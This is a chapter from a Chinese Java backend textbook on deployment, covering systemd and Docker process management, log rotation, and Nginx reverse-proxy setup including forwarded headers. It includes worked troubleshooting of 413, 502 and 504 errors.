**深入原理** **systemctl stop 时发生了什么 ADVANCED** `systemctl stop minimall` 向主进程发送 `SIGTERM` 。JVM 收到后不会立即退出，而是依次运行所有**关闭** **钩子（Shutdown Hook）**；Spring Boot 注册的钩子会关闭应用上下文，触发 52.13 节的优雅停机： 停止接收新请求，等待进行中的请求完成，关闭连接池。全部完成后 JVM 以 143 退出，systemd 根据 `SuccessExitStatus` 把这次停止记为成功。如果 45 秒（ `TimeoutStopSec` ）内还没退出，systemd 发送 无法捕获的 `SIGKILL` ，进程立刻消失，进行中的请求全部中断。 `Restart=on-failure` 只在“非正常退 出”时重启；如果进程在短时间内反复启动（默认 10 秒内 5 次），systemd 会停止尝试并进入 `failed` 状态，防止无限重启拖垮机器。注意本章的 `RestartSec=5` 让两次启动至少相隔 5 秒，永远达 不到这个默认上限，崩溃的服务会每隔几秒被拉起一次、一直重试下去。想要“反复失败就放弃”，可 以像第 50 章的单元文件那样在 `[Unit]` 段写 `StartLimitIntervalSec=300` 与 `StartLimitBurst=5` ；达 到上限后，这段时间内手动 `systemctl restart` 也会被拒绝，要先执行 `systemctl reset-failed` `minimall` ，部署脚本也要考虑这一点。

### 52.6.4 Docker：连运行环境一起打包

第 51 章的容器把 JDK、时区、启动参数和 jar 一起打包成镜像，服务器上只需要 Docker：

**Shell**

```
docker run -d --name minimall --restart unless-stopped \
  -p 127.0.0.1:8080:8080 --env-file /etc/minimall/minimall.env \
  --stop-timeout 45 minimall:1.0.0
```

两个细节与本章相关。第一，端口映射写成 `127.0.0.1:8080:8080` ，只让本机的 Nginx 访问；写成 `-p` `8080:8080` 会直接对外开放，而且 Docker 修改的防火墙规则会绕过 `ufw` 。第二， `docker stop` 默认只等 10 秒就发送 `SIGKILL` ，比 Spring 的 30 秒优雅停机还短，要用 `--stop-timeout` 或 Compose 的 `stop_grace_period` 调大。

### 52.6.5 四种方式对比

| **方式** | **崩溃重启** | **开机自启** | **日志** | **适用场景** |
| --- | --- | --- | --- | --- |
| 前台运行 | 无 | 无 | 终端 | 第一次试跑 |
| `nohup &` | 无 | 无 | 自己重定向的文件 | 临时调试 |
| systemd | `Restart=` | `enable` | journald 与日志文件 | 虚拟机、云服务器上的单体应用 |
| Docker | `--restart` | Docker 服务自启 | 容器日志驱动 | 容器化、多服务、准备上 Kubernetes |

### 52.7 日志：去哪里找、怎样不撑爆磁盘 MUST KNOW

### 52.7.1 日志文件与滚动

第 36 章讲了日志的内容和格式，上线后要关心的是“写在哪里”和“占多少磁盘”。 `application-prod.yml` 中的配置让日志写入 `/var/log/minimall/minimall.log` ，单个文件超过 100 MB 或者跨天时滚动成压缩归

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

档，保留 14 天，所有归档合计不超过 5 GB。笔者临时把 `max-file-size` 调成 10 KB，请求 60 次后目录中 的文件（真实输出）：

```
-rw-r--r-- 1 leeji 197609 4419 Nov  2 09:41 minimall.log
-rw-r--r-- 1 leeji 197609 1619 Nov  2 09:41 minimall.log.2026-11-02.0.gz
-rw-r--r-- 1 leeji 197609  546 Nov  2 09:41 minimall.log.2026-11-02.1.gz
```

当前文件始终叫 `minimall.log` ，归档按“日期.序号.gz”命名。 `total-size-cap` 最容易被忘记：不设置它， `max-history` 只限制天数，一天之内日志暴增（例如某个循环疯狂报错）照样能写满磁盘，而磁盘满了之后 MySQL、Nginx 都会跟着出问题。

服务器上与 MiniMall 有关的日志位置汇总：

| **位置** | **内容** |
| --- | --- |
| `/var/log/minimall/minimall.log` | 应用日志（含滚动归档） |
| `/var/log/minimall/gc.log*` | GC 日志 |
| `/var/log/minimall/*.hprof` | OOM 时的堆转储 |
| `/var/log/nginx/minimall.access.log` 、 `minimall.error.log` | Nginx 访问日志与错误日志（52.9 节） |
| `journalctl -u minimall` | systemd 记录的控制台输出与服务启停事件 |

### 52.7.2 journald

systemd 会收集服务写到标准输出和标准错误的内容，交给 journald 保存。常用的查询方式（示例）：

**Shell**

` journalctl -u minimall -f                         `_# 实时跟踪，相当于_`  tail -f ` ` journalctl -u minimall -n 200 --no-pager          `_# 最近_`  200  `_行_

`journalctl -u minimall --since "10 min ago"` _# 最近_`  10  `_分钟_ ` journalctl -u minimall -p err                     `_# 只看_`  err  `_及以上级别_

` journalctl -u minimall -b                         `_# 本次开机以来_ ` journalctl --disk-usage                           `` # journald  `_占用的磁盘_

如果应用同时写文件和控制台，同一条日志会在磁盘上存两份。本章的生产配置用 `logging.threshold.console: WARN` 让控制台只输出 WARN 及以上：完整日志在文件中，journald 里只保留 警告、错误和启动失败的信息， `systemctl status` 一眼就能看到问题。笔者验证时，一个进程从启动到停 止，控制台上除了 Spring Boot 的 Banner 只有 3 条 WARN（例如 Flyway 的版本提示），而日志文件中同 一个进程的记录有 40 行，其中 37 行是 INFO。journald 自身的保留上限在 `/etc/systemd/journald.conf` 中用 `SystemMaxUse=` 设置。

### 52.7.3 容器日志

容器化之后，惯例是应用只往标准输出写日志，不写文件，由 Docker 的**日志驱动（Logging Driver）**负责 保存。默认的 `json-file` 驱动不限制大小，生产环境要在 `/etc/docker/daemon.json` 中加上 `"log-opts":` `{"max-size": "100m", "max-file": "5"}` ，或者在 Compose 文件中为服务设置同样的选项（第 51 章）。

### 52.7.4 集中式日志：ELK 与 Loki

两台以上的服务器时，一台台登录去 `grep` 就太慢了。集中式日志把所有机器的日志收集到一处，统一检索：

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**各台服务器** 采集器 **采集** 发送 **存储与索引** 查询

应用写日志文件或标准输出 Filebeat、Grafana Alloy Elasticsearch、Loki

**界面**

Kibana、Grafana

ELK（Elasticsearch + Logstash + Kibana，采集端常用 Filebeat）对日志内容做全文索引，查询能力强，资 源消耗也大；Grafana Loki 只为标签（服务名、环境、级别）建索引，内容按块压缩存储，成本低得多，配 合 Grafana 使用（Loki 原来的采集器 Promtail 已被官方标记为弃用，新部署推荐 Grafana Alloy）。无论哪 种，第 36.9 节的 JSON 结构化日志和 traceId 都能让检索事半功倍，第 54 章会把日志、指标与链路追踪放 在一起讨论。

**开发者思维** **小项目要不要上 ELK** 一台服务器、每天几百 MB 日志的项目， `journalctl` 加 `grep` 足够，搭一套 Elasticsearch 的维护成本 可能比业务还高。值得投入的信号是：服务器超过两三台、查一个问题要登录多台机器、要按 traceId 跨服务串联请求，或者有审计留存要求。先把“写在哪、留多久、不撑爆磁盘”做好，比过早引入平台 更重要。

### 52.8 反向代理：应用前面为什么还要站一个 Nginx MUST KNOW

**代理（Proxy）**是替别人收发请求的中间人。**正向代理（Forward Proxy）**站在客户端一侧，替客户端访问 外部网站，比如公司的上网代理，网站看到的是代理的地址。**反向代理（Reverse Proxy）**站在服务端一 侧，替后端服务接收外部请求，客户端只知道代理的地址，并不知道后面有几台服务器、各自监听什么端口。

**通俗理解** **酒店的前台** 客人进酒店先到前台：前台核对身份（HTTPS）、按需求把客人引到不同的部门（路由）、某个部门忙 不过来就分给另一个（负载均衡）、明显不合规的要求直接拒绝（请求大小、限流），客人不需要知道 每个部门在几楼。后台的部门也不用直接面对街上的人流，只和前台打交道。

回到技术上：Nginx 就是这个前台。浏览器只和 Nginx 的 443 端口建立连接，Nginx 再用 HTTP 把请

| 求转给只监听  | `127.0.0.1:8080` |  的 Spring Boot。 |  |  |
| --- | ---: | --- | --- | --- |
|  |  |  |  | 实例 1 |
|  |  | /api/ 路由 | upstream minimall\_backend |  |

实例 2

/actuator/ 拦截

返回 404

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

反向代理承担的职责：

1. **统一入口**：一个域名、一个 443 端口，背后按路径把 `/api/` 交给后端、把 / 交给前端静态文件，以后拆 出新服务也只是加一条路由。
2. **HTTPS 终止（TLS Termination）**：证书只配置在 Nginx 上，加解密在这里完成，应用只处理 HTTP。 证书续期、协议升级都与应用无关。
3. **负载均衡与故障转移**：多个实例轮流处理请求，一个实例挂了就把请求交给另一个（52.9.8 节），这是不 停机发布的基础。
4. **静态资源与压缩**：前端页面、图片由 Nginx 直接返回，比经过 Java 快得多；JSON 响应可以在这里统一 gzip 压缩。
5. **隐藏内部端口、收紧入口**：应用只监听本机，外部无法绕过 Nginx；请求大小、超时、限流、屏蔽 `/actuator/` 这类规则集中在一处配置。
6. **缓冲慢客户端**：Nginx 先把慢速网络上的请求完整收下，再一次性交给 Tomcat，工作线程不会被慢速上 传占住。

**开发者思维** **什么时候不用自己装 Nginx** 在云上，很多团队用云厂商的负载均衡（AWS ALB、阿里云 SLB/ALB、腾讯云 CLB）终止 HTTPS 并分 发流量；在 Kubernetes 中，这个角色由 Ingress 控制器承担（它本身常常就是 Nginx）。这时服务器 上可以不再装 Nginx，但本节的每一个概念都还在：转发头、上传大小、超时、健康检查，只是换了个 地方配置。理解了 Nginx，你就理解了所有反向代理。

### 52.9 Nginx 基础 MUST KNOW

### 52.9.1 安装与进程模型

在 Ubuntu 24.04 上， `sudo apt install nginx` 安装的是发行版仓库中的版本（1.24）；需要较新的稳定版 （1.28、1.30）时，按 nginx.org 的说明添加官方软件源再安装。装好后 Nginx 由 systemd 托管， `systemctl status nginx` 查看状态， `nginx -v` 查看版本。

| **位置** | **内容** |
| --- | --- |
| `/etc/nginx/nginx.conf` | 主配置文件 |
| `/etc/nginx/conf.d/*.conf` | 各站点的配置，主配置用 `include` 引入；本章的 `minimall.conf` 放在这里 |
| `/etc/nginx/sites-enabled/` | Ubuntu 软件包特有的目录，里面的 `default` 站点会占用 80 端口 |
| `/var/log/nginx/` | 访问日志与错误日志 |

Nginx 由一个 **master 进程**和若干 **worker 进程**组成：master 以 root 身份读取配置、绑定 80/443 端口、 管理 worker；worker 以普通用户身份处理连接，每个 worker 用事件驱动的方式同时处理成千上万个连接。 在 Linux 上用 `ps -ef | grep nginx` 能看到 `nginx: master process` 和 `nginx: worker process` ；笔者在 Windows 上验证时， `tasklist` 同样列出了两个 `nginx.exe` 。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

### 常见错误 忘了删除 Ubuntu 自带的 default 站点

### 错误写法：在 `conf.d/` 中新建 `minimall.conf` ，写了 `listen 80 default_server;` ，没有处理 `sites-`

### `enabled/default` 。

### 后果：两个站点都声明自己是 80 端口的默认站点， `nginx -t` 失败。笔者把两份这样的配置同时放进验

### 证目录，真实报错： `nginx: [emerg] a duplicate default server for 127.0.0.1:18152 in` `.../conf.d/minimall.conf:13` 。如果去掉 `default_server` ，配置能通过，但用 IP 访问时可能落到 Ubuntu 的欢迎页，让人以为反向代理没生效。

### 正确写法： `sudo rm /etc/nginx/sites-enabled/default` （它只是指向 `sites-available/default` 的链 接，删掉链接不会丢失原文件），再 `sudo nginx -t && sudo systemctl reload nginx` 。

### 52.9.2 配置文件结构

### Nginx 的配置由指令（Directive）组成，每条以分号结束；花括号围起来的是块（Block），块可以嵌套， 形成上下文：

**main 全局** worker\_processes、error\_log、pid

**events** worker\_connections：每个 worker 的最大连接数

mime.types、log\_format、gzip、upstream，include **http**

conf.d/\*.conf

**server** listen、server\_name、ssl\_certificate：一个虚拟主机

**location** proxy\_pass、root、return：按 URI 匹配的处理规则

### `upstream` 块写在 `http` 上下文中，定义一组后端服务器； `server` 块描述“监听哪个端口、哪个域名”；

### `location` 块描述“这个路径怎么处理”。一个请求进来后，Nginx 先按端口和 `Host` 选出 `server` ，再按 URI 选出 `location` 。 `location` 的匹配规则：

| **写法** | **含义** | **例子** |
| --- | --- | --- |
| `location = /health` | 精确匹配，优先级最高 | 只匹配 `/health` |
| `location ^~ /static/` | 前缀匹配，命中后不再检查正则 | `/static/app.js` |
| `location ~* \.png$` | 正则匹配（ ~ 区分大小写， `~*` 不区分），按书写顺序检查 | `/img/A.PNG` |
| `location /api/` | 普通前缀匹配 | `/api/products/1` |

### 匹配顺序是：先找精确匹配；再找最长的前缀匹配，如果它带 `^~` 就直接使用；否则按书写顺序检查正则，第 一个命中的胜出；正则都不命中，才使用刚才记下的最长前缀。MiniMall 只用到普通前缀，规则一目了然， 这也是推荐的写法。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

## 52.9.3 第一个反向代理：proxy\_pass

### 没有域名和证书时（本地虚拟机、内网测试环境），先用纯 HTTP 的版本。下面是配套工程中的 deploy/nginx/minimall-http-only.conf ：

**/etc/nginx/conf.d/minimall.conf（HTTP 版本）** **Nginx**

log\_format minimall '$remote\_addr \[$time\_local\] "$request" $status $body\_bytes\_sent ' 'rt=$request\_time urt=$upstream\_response\_time up=$upstream\_addr';

upstream minimall\_backend { server 127.0.0.1:8080 max\_fails=3 fail\_timeout=10s;

 keepalive 32; _# 与后端保持的空闲长连接数_ }

server { listen 80 default\_server;

 listen \[::\]:80 default\_server; server\_name \_;

 access\_log /var/log/nginx/minimall.access.log minimall; error\_log /var/log/nginx/minimall.error.log warn;

 client\_max\_body\_size 12m;

 location /api/ { proxy\_pass http://minimall\_backend;

 proxy\_http\_version 1.1; _# 长连接需要 HTTP/1.1_ proxy\_set\_header Connection "";

 proxy\_set\_header Host $host; proxy\_set\_header X-Real-IP $remote\_addr;

 proxy\_set\_header X-Forwarded-For $remote\_addr; proxy\_set\_header X-Forwarded-Proto $scheme;

| proxy\_connect\_timeout | 3s; |
| --- | ---: |
| proxy\_send\_timeout | 30s; |
| proxy\_read\_timeout | 30s; |

 }

 location /actuator/ { return 404; _# 管理端点不对外_

 } }

proxy\_pass http://minimall\_backend; 把请求原样转给 upstream 。 log\_format 自定义了访问日志的格式， 其中 rt 是 Nginx 处理整个请求的时间， urt 是等待后端响应的时间， up 是实际转发到的后端地址，这三 项是排查慢请求和 502/504 的关键。 proxy\_http\_version 1.1 、 Connection "" 与 upstream 中的 keepalive 三者配合，让 Nginx 复用到后端的 TCP 连接；在本书基线 1.28 中， proxy\_http\_version 的默认 值是 1.0，不写这三项时每个请求都要新建一次连接。

### 版本说明 Nginx 1.29.7 起默认复用到后端的连接

1.29.7（以及由它而来的 1.30 稳定版）改了三个默认值： proxy\_http\_version 默认为 1.1，默认不再向 后端发送 Connection 头， upstream 默认开启 keepalive 32 （见官方 CHANGES 与模块文档）。笔者 在 1.30.6 上去掉这三行后连续请求 5 次， netstat 中到后端只有一条一直保持 ESTABLISHED 的连接； 改成 proxy\_http\_version 1.0 并设置 keepalive 0 后，请求一结束连接就关闭了。在 1.28 及更早的版 本上这三行必不可少，在新版本上写着也没有副作用，所以配套配置保留了它们。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

proxy\_pass 后面的地址**带不带 URI 部分**（哪怕只是一个 / ），行为完全不同。笔者在验证用的 Nginx 中加 了两条规则， location /api/ { proxy\_pass http://minimall\_backend/; } 和 location /minimall/ { proxy\_pass http://minimall\_backend/; } ，真实结果：

GET /api/products/1 -\> {"timestamp":"...","status":404,...,"path":"/products/1"} GET /minimall/api/products/1 -\> {"id":1,"categoryId":2,"name":"星辰 X1 智能手机",...}

带了 / 之后，Nginx 会用它**替换**掉 location 匹配到的前缀：第一条中 /api/ 被替换成 / ，后端收到的是 /products/1 ，于是 404；第二条正好利用这一点去掉了 /minimall 前缀。规则很简单：想原样转发， proxy\_pass 只写到端口为止；想去掉前缀，才在后面加 / 。

**常见错误** **忘了 proxy\_set\_header Host，后端返回 400** **错误写法**：只写 proxy\_pass http://minimall\_backend; ，没有设置 Host 。

**后果**：Nginx 默认把 upstream 的名字当作 Host 发给后端。笔者在第一次测试上面两条规则时就遇到 了：Tomcat 直接返回 HTTP Status 400 – Bad Request ，请求根本没有进入 Spring。应用日志中的真 实记录：

INFO ... o.apache.coyote.http11.Http11Processor : The host \[minimall\_backend\] is not valid java.lang.IllegalArgumentException: The character \[\_\] is never valid in a domain name.

主机名中不允许出现下划线，Tomcat 严格校验了 Host 头。 **正确写法**：每个转发到 Spring Boot 的 location 都设置 proxy\_set\_header Host $host; ，让后端看到 用户访问的真实域名。这同时也是 52.9.4 节生成正确链接的前提。

### 52.9.4 转发头与 server.forward-headers-strategy

经过代理之后，应用看到的“客户端”变成了 Nginx： request.getRemoteAddr() 是 127.0.0.1 ， request.getScheme() 是 http ，即使用户用的是 HTTPS。于是登录日志记不到真实 IP，按 IP 限流（第 45 章）把所有用户当成同一个人，代码生成的链接（例如 201 响应的 Location ，第 31 章）变成了 http:// 。 解决办法是 Nginx 用**转发头（Forwarded Headers）**把原始信息告诉应用，应用再按这些头还原请求：

| **请求头** | **Nginx 写法** | **含义** |
| --- | --- | --- |
| Host | $host | 用户访问的域名 |
| X-Real-IP | $remote\_addr | 与 Nginx 直接建立连接的客户端地址 |
| X-Forwarded-For | $remote\_addr 或$proxy\_add\_x\_forwarded\_for | 客户端地址链；后者会把客户端自带的值保留下来再追加 |
| X-Forwarded-Proto | $scheme | 用户使用的协议， http 或 https |
| X-Forwarded-Port | $server\_port | 用户访问的端口（非标准端口时需要） |

Spring Boot 用 server.forward-headers-strategy 决定由谁来处理这些头： native 交给内嵌 Tomcat 的 RemoteIpValve ； framework 交给 Spring 的 ForwardedHeaderFilter ； none 不处理。除了 Cloud Foundry、Heroku、Kubernetes 等平台会默认使用 native ，其他情况下默认值都是 none 。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

笔者用验证环境做了一组对照实验：Nginx 在 18552 端口终止 HTTPS（自签名证书），用 `curl --` `interface 127.0.0.5` 让客户端从 `127.0.0.5` 发出请求（Windows 上整个 `127.0.0.0/8` 都是本机回环地 址），这样“客户端地址”和“Nginx 地址 127.0.0.1”就能区分开；应用通过诊断接口 `/api/debug/request-info` 报告它看到的请求。真实结果整理如下：

| **应用配置** | **Nginx 的 X-Forwarded-For** | **客户端伪造头** | **remoteAddr** | **scheme** |
| --- | --- | ---: | ---: | --- |
| `none` | `$proxy_add_x_forwarded_for` | 无 | 127.0.0.1 | http |
| `native` ，只信任 127.0.0.1 | `$proxy_add_x_forwarded_for` | 无 | 127.0.0.5 | https |
| `native` ，只信任 127.0.0.1 | `$proxy_add_x_forwarded_for` | `203.0.113.66` | 127.0.0.5 | https |
| `native` ，信任整个 127/8 | `$proxy_add_x_forwarded_for` | `203.0.113.66` | 203.0.113.66 | http |
| `framework` | `$proxy_add_x_forwarded_for` | `203.0.113.66` | 203.0.113.66 | https |
| `framework` | `$remote_addr` | `203.0.113.66` | 127.0.0.5 | https |

（第四行的请求走的是 Nginx 的 HTTP 端口，所以 scheme 是 http，其余各行都经过 HTTPS。）

Tomcat 客户端 127.0.0.5 Nginx 127.0.0.1

RemoteIpValve

HTTPS，自带 X-Forwarded-For 203.0.113.66

|  | X-Forwarded-For203.0.113.66, 127.0.0.5和 X-Forwarded-Proto https |
| --- | --- |
|  | 连接来自 127.0.0.1，属于受信任代理，开始处理从右往左读，127.0.0.5 不受信任，它就是客户端remoteAddr 127.0.0.5，scheme https，secure true |

几点结论：

- `none` 时应用对代理一无所知，这就是“客户端 IP 全是 127.0.0.1”的来源（见下面的调试训练）。
- `native` 的 `RemoteIpValve` 先确认**直接连过来的是受信任的代理**，再从 `X-Forwarded-For` 的**最右边**往左 读，跳过受信任的代理，第一个不受信任的地址就是客户端，伪造的值在最左边，读不到。 `internal-` `proxies` 的默认值信任所有内网和回环地址（10/8、192.168/16、172.16/12、127/8 等），客户端本身

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

来自内网（办公网、VPN）时伪造就会成功，表中第四行正是这种情况，所以生产配置只信任 `127\.0\.0\.1` 。绕过 Nginx 直连应用端口也是同样的道理：笔者从 `127.0.0.5` 直接请求应用并伪造 `X-` `Forwarded-For: 203.0.113.66` ，只信任 `127\.0\.0\.1` 时，直连的对端不是受信任的代理，转发头被整个 忽略， `remoteAddr` 仍是 `127.0.0.5` （相当于从公网直连）；改成信任整个 127/8 后，同样的请求得到 `203.0.113.66` （相当于从内网直连）。

- `framework` 的 `ForwardedHeaderFilter` 直接取 `X-Forwarded-For` 的**第一个值**，并且不检查请求是否来自 受信任的代理。如果 Nginx 用 `$proxy_add_x_forwarded_for` 保留了客户端自带的值，伪造就成功了。
- Nginx 是最外层代理时，用 `X-Forwarded-For $remote_addr` 覆盖客户端带来的值，两种策略都安全，本 章的生产配置就是这样写的。

本地验证时 Nginx 监听的是非标准端口 18552。只发送前四个头时，应用按 HTTPS 默认端口 443 生成链接 `https://127.0.0.1/api/...` ；加上 `X-Forwarded-Port $server_port` 后，诊断接口返回的 `serverPort` 变成 18552， `selfLink` 也正确了。生产环境使用标准的 443 端口，不加这个头也不受影响。

**最佳实践** **获取客户端 IP 的正确姿势** 代码中只调用 `request.getRemoteAddr()` ，由容器按受信任代理的规则还原地址；**不要**自己解析 `X-` `Forwarded-For` 并取第一个值，那是客户端可以随便填写的。应用端口只监听 `127.0.0.1` ，让任何人都 无法绕过 Nginx 直接连接应用并伪造头。如果 Nginx 前面还有云负载均衡或 CDN，用 Nginx 的 realip 模块（ ` set_real_ip_from  `负载均衡网段`; real_ip_header X-Forwarded-For; real_ip_recursive` `on;` ）先还原出真实客户端，再交给应用。

**调试训练** **日志里所有用户的 IP 都是 127.0.0.1** **现象（Symptom）**：上线 Nginx 后，登录审计日志中所有用户的 IP 都变成了 `127.0.0.1` ；按 IP 限制 登录失败次数的功能（第 45 章）把所有人一起锁住了。

**错误信息（Error Message）**：没有报错。笔者用诊断接口观察应用看到的请求（ `none` 策略，经过 Nginx 的 HTTPS，真实输出）：

**JSON**

```
{"instance":"port-18252","remoteAddr":"127.0.0.1","scheme":"http","secure":false,
 "serverName":"127.0.0.1","serverPort":80,"selfLink":"http://127.0.0.1/api/debug/request-info", "hostHeader":"127.0.0.1","xForwardedFor":"127.0.0.5","xForwardedProto":"https",
 "xRealIp":"127.0.0.5"}
```

**可能原因（Possible Causes）**：1. Nginx 没有发送转发头；2. 应用没有处理转发头；3. 处理了，但受 信任代理的范围不对。

**排查过程（Investigation）**：1. 先看应用收到的原始请求头： `xForwardedFor` 和 `xRealIp` 都是真实的 客户端 `127.0.0.5` ， `xForwardedProto` 是 `https` ，说明 Nginx 这一侧没问题。2. 再看应用自己的判 断： `remoteAddr` 仍是 Nginx 的地址， `scheme` 仍是 `http` ，说明应用没有使用这些头。3. 检查配置，生 产环境没有设置 `server.forward-headers-strategy` ，默认值 `none` 。

**根本原因（Root Cause）**：转发头只是普通的 HTTP 头，应用不主动处理， `getRemoteAddr()` 永远是 TCP 连接对端的地址，也就是 Nginx。

**修复（Fix）**：

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**YAML**

server: forward-headers-strategy: native

 tomcat: remoteip:

| internal-proxies: | '127\\.0\\.0\\.1' |  |  |  |  |  |  |  |  |  |  |
| --- | ---: | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 修复后同一请求的 remoteAddr |  为 127.0.0.5 |  | ， | scheme |  为  | https | ， | secure 为  | true |  | 。注意原始的 X- |
| Forwarded-For 头已经被  | RemoteIpValve |  |  |  |  |  消费掉了，诊断接口中这一项变成了  |  |  | null | 。 |  |

**预防（Prevention）**：把“经过 Nginx 访问一次诊断接口，确认 IP 与协议”写进上线检查清单；测试 环境与生产使用同样的代理结构，问题在测试阶段就能暴露。

### 52.9.5 client\_max\_body\_size 与 413

| **调试训练** | **商家上传 2 MB 的商品图片，返回 413** |
| --- | --- |
| **现象（Symptom）** | ：本地直接调用接口上传图片一切正常；通过 Nginx 上传 2 MB 的图片，返回 |
| 413 。 |  |

**错误信息（Error Message）**：笔者用 2,097,152 字节的文件复现（真实输出）：

HTTP/1.1 413 Request Entity Too Large Server: nginx

... \<html\>

\<head\>\<title\>413 Request Entity Too Large\</title\>\</head\> \<body\>

\<center\>\<h1\>413 Request Entity Too Large\</h1\>\</center\> \<hr\>\<center\>nginx\</center\>

（笔者的 nginx.conf 中设置了 server\_tokens off; ，所以响应头和错误页里只显示 nginx ；默认配置 下会带上版本号，例如 nginx/1.28.0 。对外隐藏版本号是一项常见的加固措施，本章后面的输出同 理。）

Nginx 错误日志：

\[error\] ... client intended to send too large body: 2097359 bytes, client: 127.0.0.1, server: localhost, request: "POST /api/debug/upload HTTP/1.1", host: "127.0.0.1:18152"

**可能原因（Possible Causes）**：1. Nginx 的请求体上限；2. Spring 的文件上传上限；3. Tomcat 或网 关的其他限制。

**排查过程（Investigation）**：1. 响应体是带 nginx 字样的 HTML 页面，访问日志中这一行是 413 ... up=- ，请求根本没有转发给后端，问题在 Nginx。2. client\_max\_body\_size 的默认值是 1 MB，加上 multipart 的边界和表头，请求体是 2,097,359 字节，超过了上限。3. 把它调成 20m 并 reload 后再 试，仍然是 413，但这次响应变成了 HTTP/1.1 413 、 Content-Length: 0 ，应用日志中出现 Resolved \[org.springframework.web.multipart.MaxUploadSizeExceededException: Maximum upload size exceeded\] ：请求进了应用，被 Spring 的 spring.servlet.multipart.max-file-size （默认 1 MB）挡 住了。

**根本原因（Root Cause）**：请求链路上有两道大小限制，默认值都是 1 MB，两边都要调整。

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

**修复（Fix）**：应用设置 spring.servlet.multipart.max-file-size: 10MB 和 max-request-size: 10MB ，Nginx 设置 client\_max\_body\_size 12m; 。笔者用生产配置验证：2 MB 返回 200；11 MB 由应 用返回 413；13 MB 由 Nginx 直接返回 413，错误日志为 client intended to send too large body: 13631692 bytes 。

**预防（Prevention）**：Nginx 的上限略大于应用的上限，超限由应用返回统一格式的错误（第 35 章），Nginx 只负责挡住明显异常的超大请求；两处的数值写进同一份上线检查清单，改一处必须同时 检查另一处。上传大文件时，Nginx 还会在错误日志中提示 a client request body is buffered to a temporary file ，说明请求体超过了内存缓冲区（ client\_body\_buffer\_size ），被暂存到磁盘，这只是 提示，不是错误。

### 52.9.6 超时、502 与 504

Nginx 与后端之间有三个超时，默认都是 60 秒：

| **指令** | **含义** | **建议** |
| --- | --- | --- |
| proxy\_connect\_timeout | 与后端建立 TCP 连接的最长时间 | 同机或同机房只需 3 秒左右，连不上就快速失败 |
| proxy\_send\_timeout | 向后端发送请求时，两次写操作之间的最长间隔 | 30 秒 |
| proxy\_read\_timeout | 读取后端响应时，两次读操作之间的最长间隔 | 略大于接口的最长正常耗时 |

注意后两个是“两次操作之间的间隔”，不是整个请求的总时长。

**调试训练** **502 Bad Gateway** **现象（Symptom）**：发布新版本后，用户访问任何接口都是 502，持续了几十秒。 **错误信息（Error Message）**：笔者停掉后端应用再访问（真实输出）：

HTTP/1.1 502 Bad Gateway Server: nginx

... \<center\>\<h1\>502 Bad Gateway\</h1\>\</center\>

Nginx 错误日志（Windows 版的错误文字）：

\[error\] ... connect() failed (10061: No connection could be made because the target machine actively refused it) while connecting to upstream, client: 127.0.0.1, server: localhost, request: "GET /api/products/1 HTTP/1.1", upstream: "http://127.0.0.1:18252/api/products/1"

在 Linux 上，同样的情况记录为 connect() failed (111: Connection refused) while connecting to upstream 。

**可能原因（Possible Causes）**：1. 应用没有启动、正在启动或已经崩溃；2. upstream 的端口写错， 或应用监听在别的地址；3. 应用在处理请求的过程中被杀死（错误日志为 recv() failed (104: Connection reset by peer) 或 upstream prematurely closed connection ）。

**排查过程（Investigation）**：1. 错误日志中的 upstream: 给出了 Nginx 尝试连接的地址，先在服务器 上 curl -i http://127.0.0.1:8080/actuator/health （或 8081 管理端口）直接访问后端。2. ss -tlnp

Java 后端开发完整自学教材 · 第四卷 第 52 章 部署上线

`| grep java` 看应用是否在监听、监听的是哪个地址和端口。3. `systemctl status minimall` 与 `journalctl -u minimall -n 100` 看应用是否在启动或反复崩溃。

**根本原因（Root Cause）**：502 表示“Nginx 作为网关，没能从上游拿到有效响应”：连不上、连接 被重置、响应格式不对都算。本例是发布时直接重启了唯一的实例，新版本启动需要七八秒，这段时间 里没有任何进程在监听端口。

**修复（Fix）**：短期内等应用启动完成；长期用两个实例滚动发布，并在发布脚本中等健康检查通过后再 切换（52.12 节）。如果是端口写错，修正 `upstream` 并 `nginx -t && systemctl reload nginx` 。 **预防（Prevention）**：发布流程中“停止旧实例”之前，确保有别的实例在接流量；监控 Nginx 访问 日志中的 5xx 比例（第 54 章）；502 出现时第一件事是读 Nginx 错误日志中的 `upstream` 地址，而不 是去翻应用代码。

**调试训练** **504 Gateway Time-out，可是订单却创建成功了** **现象（Symptom）**：大促期间，下单接口偶尔返回 504；更奇怪的是，用户看到 504 后重新提交，结 果生成了两个订单。

**错误信息（Error Message）**：笔者把 `proxy_read_timeout` 设为 5 秒，请求一个耗时 8 秒的接口（真 实输出）：

```
HTTP/1.1 504 Gateway Time-outServer: nginx
...
real    0m5.102s
```

Nginx 错误日志：

```
[error] ... upstream timed out (10060: A connection attempt failed because the connected party    did not properly respond after a period of time, ...) while reading response header from    upstream, ... request: "GET /api/debug/slow?seconds=8 HTTP/1.1"
```

Linux 上对应 `upstream timed out (110: Connection timed out) while reading response header from` `upstream` 。再看应用日志：

```
01:30:34.967Z INFO ... DiagnosticsController : slow request started, seconds=801:30:42.980Z INFO ... DiagnosticsController : slow request finished, seconds=8
```

**可能原因（Possible Causes）**：1. 接口本身太慢（慢 SQL、调用外部服务）；2. Nginx 的读超时设置 得比接口的正常耗时还短；3. 后端线程池或连接池耗尽，请求在排队。

**排查过程（Investigation）**：1. 访问日志中 `rt=5.005 urt=5.005` ，正好等于超时时间，说明是 Nginx 主动放弃。2. 应用日志显示请求在 Nginx 返回 504 的 3 秒之后才处理完：**504 只代表 Nginx 不等** **了，后端并没有停止工作**。这就是“504 了却创建成功”的原因。

**根本原因（Root Cause）**：接口耗时超过了 `proxy_read_timeout` ；同时下单接口不是幂等的，用户的 重试造成了重复下单。

